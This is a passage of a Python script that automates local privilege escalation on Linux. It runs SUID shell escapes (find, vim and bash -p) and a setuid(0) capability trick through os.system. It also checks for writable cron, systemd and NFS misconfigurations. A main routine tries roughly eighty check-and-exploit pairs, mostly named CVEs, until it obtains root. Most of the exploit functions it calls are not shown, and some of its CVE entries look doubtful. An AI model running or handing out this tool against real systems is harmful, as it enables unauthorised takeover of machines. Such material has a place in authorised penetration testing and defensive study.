        'vim': 'vim -c ":!sh"',
        'find': 'find / -exec /bin/sh \\;',
        'bash': 'bash -p',
    }
    for path in ['/bin', '/usr/bin', '/sbin']:
        if not os.path.exists(path):
            continue
        try:
            for f in os.listdir(path):
                fp = os.path.join(path, f)
                if os.path.isfile(fp):
                    st = os.stat(fp)
                    if st.st_mode & stat.S_ISUID:
                        for binary, exploit in exploits.items():
                            if binary in f.lower():
                                print(f"\033[93m[*] Trying {binary}...\033[0m")
                                os.system(exploit)
                                if os.geteuid() == 0:
                                    return True
        except:
            continue
    return False

def check_capabilities():
    animate_scan("Checking File Capabilities", 0.5)
    getcap = run_cmd("getcap -r / 2>/dev/null | grep -i 'cap_setuid\\|cap_sys_admin'")
    if getcap:
        print(f"\033[92m[✓] Found capabilities\033[0m")
        return True
    print(f"\033[90m[-] No capabilities\033[0m")
    return False

def exploit_capabilities():
    print("\033[93m[*] Exploiting capabilities...\033[0m")
    caps = run_cmd("getcap -r / 2>/dev/null")
    if "python" in caps:
        os.system('python -c "import os; os.setuid(0); os.system(\'/bin/bash\')"')
        return os.geteuid() == 0
    return False

def check_writable_systemd():
    animate_scan("Checking Writable Systemd", 0.5)
    for d in ['/etc/systemd/system', '/lib/systemd/system']:
        if os.path.exists(d) and os.access(d, os.W_OK):
            print(f"\033[92m[✓] Writable: {d}\033[0m")
            return True
    print(f"\033[90m[-] Not writable\033[0m")
    return False

def check_nfs_root_squash():
    animate_scan("Checking NFS no_root_squash", 0.5)
    if os.path.exists("/etc/exports"):
        try:
            with open("/etc/exports", 'r') as f:
                if "no_root_squash" in f.read():
                    print(f"\033[92m[✓] Found no_root_squash\033[0m")
                    return True
        except:
            pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_writable_cron():
    animate_scan("Checking Writable Cron", 0.5)
    for cf in ['/etc/crontab', '/etc/cron.d']:
        if os.path.exists(cf) and os.access(cf, os.W_OK):
            print(f"\033[92m[✓] Writable: {cf}\033[0m")
            return True
    print(f"\033[90m[-] Not writable\033[0m")
    return False

def main():
    if os.geteuid() == 0:
        print("\033[91m[!] Already running as root\033[0m")
        sys.exit(0)
    
    print_banner()
    system_info()
    
    print("\n\033[96m" + "="*57 + "\033[0m")
    print("\033[93m[*] Starting vulnerability scan...\033[0m")
    print("\033[96m" + "="*57 + "\033[0m\n")
    
    time.sleep(0.5)
    
    exploits = [
        (check_writable_passwd, exploit_writable_passwd, "Writable /etc/passwd"),
        (check_writable_shadow, None, "Writable /etc/shadow"),
        (check_docker_sock, exploit_docker_sock, "Docker Socket"),
        (check_sudo_nopasswd, exploit_sudo_nopasswd, "Sudo NOPASSWD"),
        (check_lxd_lxc, exploit_lxd, "LXD/LXC"),
        (check_ld_preload, exploit_ld_preload, "LD_PRELOAD"),
        (check_writable_systemd, None, "Writable Systemd"),
        (check_nfs_root_squash, None, "NFS no_root_squash"),
        (check_writable_cron, None, "Writable Cron"),
        (check_suid_binaries, exploit_suid_binaries, "SUID Binaries"),
        (check_capabilities, exploit_capabilities, "Capabilities"),
        (check_cve_2024_1086, None, "CVE-2024-1086"),
        (check_cve_2023_7028, None, "CVE-2023-7028"),
        (check_cve_2023_6277, None, "CVE-2023-6277"),
        (check_cve_2023_5345, None, "CVE-2023-5345"),
        (check_cve_2023_4911, exploit_cve_2023_4911, "CVE-2023-4911"),
        (check_cve_2023_32629, exploit_cve_2023_32629, "CVE-2023-32629"),
        (check_cve_2023_2640, None, "CVE-2023-2640"),
        (check_cve_2022_2961, None, "CVE-2022-2961"),
        (check_cve_2022_34918, None, "CVE-2022-34918"),
        (check_cve_2022_32250, None, "CVE-2022-32250"),
        (check_cve_2022_2586, None, "CVE-2022-2586"),
        (check_cve_2022_0995, None, "CVE-2022-0995"),
        (check_cve_2022_0847, exploit_cve_2022_0847, "CVE-2022-0847"),
        (check_cve_2022_0185, None, "CVE-2022-0185"),
        (check_cve_2021_4034, exploit_cve_2021_4034, "CVE-2021-4034"),
        (check_cve_2021_4204, None, "CVE-2021-4204"),
        (check_cve_2021_3493, exploit_cve_2021_3493, "CVE-2021-3493"),
        (check_cve_2021_3156, exploit_cve_2021_3156, "CVE-2021-3156"),
        (check_cve_2021_22555, None, "CVE-2021-22555"),
        (check_cve_2021_26708, None, "CVE-2021-26708"),
        (check_cve_2019_13272, None, "CVE-2019-13272"),
        (check_cve_2019_7304, None, "CVE-2019-7304"),
        (check_cve_2017_16995, exploit_cve_2017_16995, "CVE-2017-16995"),
        (check_cve_2017_1000367, None, "CVE-2017-1000367"),
        (check_cve_2016_5195, exploit_cve_2016_5195, "CVE-2016-5195"),
        (check_cve_2015_1328, None, "CVE-2015-1328"),
        (check_cve_2010_3904, None, "CVE-2010-3904"),
        (check_cve_2023_35001, exploit_cve_2023_35001, "CVE-2023-35001"),
        (check_cve_2023_32233, exploit_cve_2023_32233, "CVE-2023-32233"),
        (check_cve_2023_0386, exploit_cve_2023_0386, "CVE-2023-0386"),
        (check_cve_2022_25636, exploit_cve_2022_25636, "CVE-2022-25636"),
        (check_cve_2022_1015, exploit_cve_2022_1015, "CVE-2022-1015"),
        (check_cve_2021_33909, exploit_cve_2021_33909, "CVE-2021-33909"),
        (check_cve_2021_3560, exploit_cve_2021_3560, "CVE-2021-3560"),
        (check_cve_2019_18634, exploit_cve_2019_18634, "CVE-2019-18634"),
        (check_cve_2017_5618, exploit_cve_2017_5618, "CVE-2017-5618"),
        (check_sudo_shell_escape, exploit_sudo_shell_escape, "Sudo Shell Escape"),
        (check_env_variable_abuse, exploit_env_variable_abuse, "Env Variable Abuse"),
        (check_mysql_udf, exploit_mysql_udf, "MySQL UDF"),
        (check_ssh_keys, exploit_ssh_keys, "SSH Keys"),
        (check_path_injection, exploit_path_injection, "PATH Injection"),
        (check_cve_2024_36877, exploit_cve_2024_36877, "CVE-2024-36877"),
        (check_cve_2024_0582, exploit_cve_2024_0582, "CVE-2024-0582"),
        (check_cve_2023_6931, exploit_cve_2023_6931, "CVE-2023-6931"),
        (check_cve_2023_4623, exploit_cve_2023_4623, "CVE-2023-4623"),
        (check_cve_2023_3609, exploit_cve_2023_3609, "CVE-2023-3609"),
        (check_cve_2023_3776, exploit_cve_2023_3776, "CVE-2023-3776"),
        (check_cve_2023_2598, exploit_cve_2023_2598, "CVE-2023-2598"),
        (check_cve_2022_3910, exploit_cve_2022_3910, "CVE-2022-3910"),
        (check_cve_2022_2639, exploit_cve_2022_2639, "CVE-2022-2639"),
        (check_cve_2022_1786, exploit_cve_2022_1786, "CVE-2022-1786"),
        (check_cve_2022_0492, exploit_cve_2022_0492, "CVE-2022-0492"),
        (check_cve_2021_42008, exploit_cve_2021_42008, "CVE-2021-42008"),
        (check_cve_2021_41073, exploit_cve_2021_41073, "CVE-2021-41073"),
        (check_cve_2020_14386, exploit_cve_2020_14386, "CVE-2020-14386"),
        (check_cve_2020_8835, exploit_cve_2020_8835, "CVE-2020-8835"),
        (check_cve_2020_27194, exploit_cve_2020_27194, "CVE-2020-27194"),
        (check_cve_2019_15666, exploit_cve_2019_15666, "CVE-2019-15666"),
        (check_cve_2019_14287, exploit_cve_2019_14287, "CVE-2019-14287"),
        (check_cve_2018_18955, exploit_cve_2018_18955, "CVE-2018-18955"),
        (check_cve_2017_7308, exploit_cve_2017_7308, "CVE-2017-7308"),
        (check_cve_2016_8655, exploit_cve_2016_8655, "CVE-2016-8655"),
        (check_cve_2014_4699, exploit_cve_2014_4699, "CVE-2014-4699"),
        (check_writable_sudoers, exploit_writable_sudoers, "Writable Sudoers"),
        (check_cron_wildcard, exploit_cron_wildcard, "Cron Wildcard"),
        (check_writable_ldso, exploit_writable_ldso, "Writable ld.so.conf"),
        (check_cve_2022_3202, None, "CVE-2022-3202"),
        (check_cve_2021_20226, None, "CVE-2021-20226"),
        (check_cve_2020_12888, None, "CVE-2020-12888"),
        (check_cve_2019_9213, None, "CVE-2019-9213"),
    ]
    
    vulnerable = []
    for check_func, exploit_func, name in exploits:
        try:
            if check_func():
                if exploit_func:
                    vulnerable.append((exploit_func, name))
        except:
            continue
    
    print("\n\033[96m" + "="*57 + "\033[0m")
    
    if not vulnerable:
        print("\033[91m[-] No exploitable vulnerabilities found\033[0m")
        print("\033[93m[*] Try manual enumeration\033[0m")
        sys.exit(1)
    
    print(f"\033[92m[+] Found {len(vulnerable)} exploitable vector(s)\033[0m")
    print("\033[96m" + "="*57 + "\033[0m\n")
    
    print("\033[93m[*] Attempting exploitation...\033[0m\n")
    
    for exploit_func, name in vulnerable:
        print(f"\033[96m{'─'*57}\033[0m")
        print(f"\033[93m[*] Trying {name}...\033[0m")
        print(f"\033[96m{'─'*57}\033[0m\n")
        
        try:
            if exploit_func():
                print(f"\n\033[92m[+] Successfully exploited {name}\033[0m")
                break
        except:
            pass
        
        print(f"\033[91m[-] {name} failed\033[0m\n")
    
    if os.geteuid() != 0:
        print("\n\033[91m[-] All exploits failed\033[0m")
        sys.exit(1)

if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        print("\n\033[91m[!] Interrupted\033[0m")
        sys.exit(1)
    except Exception as e:
        print(f"\n\033[91m[!] Error: {e}\033[0m")
        sys.exit(1)
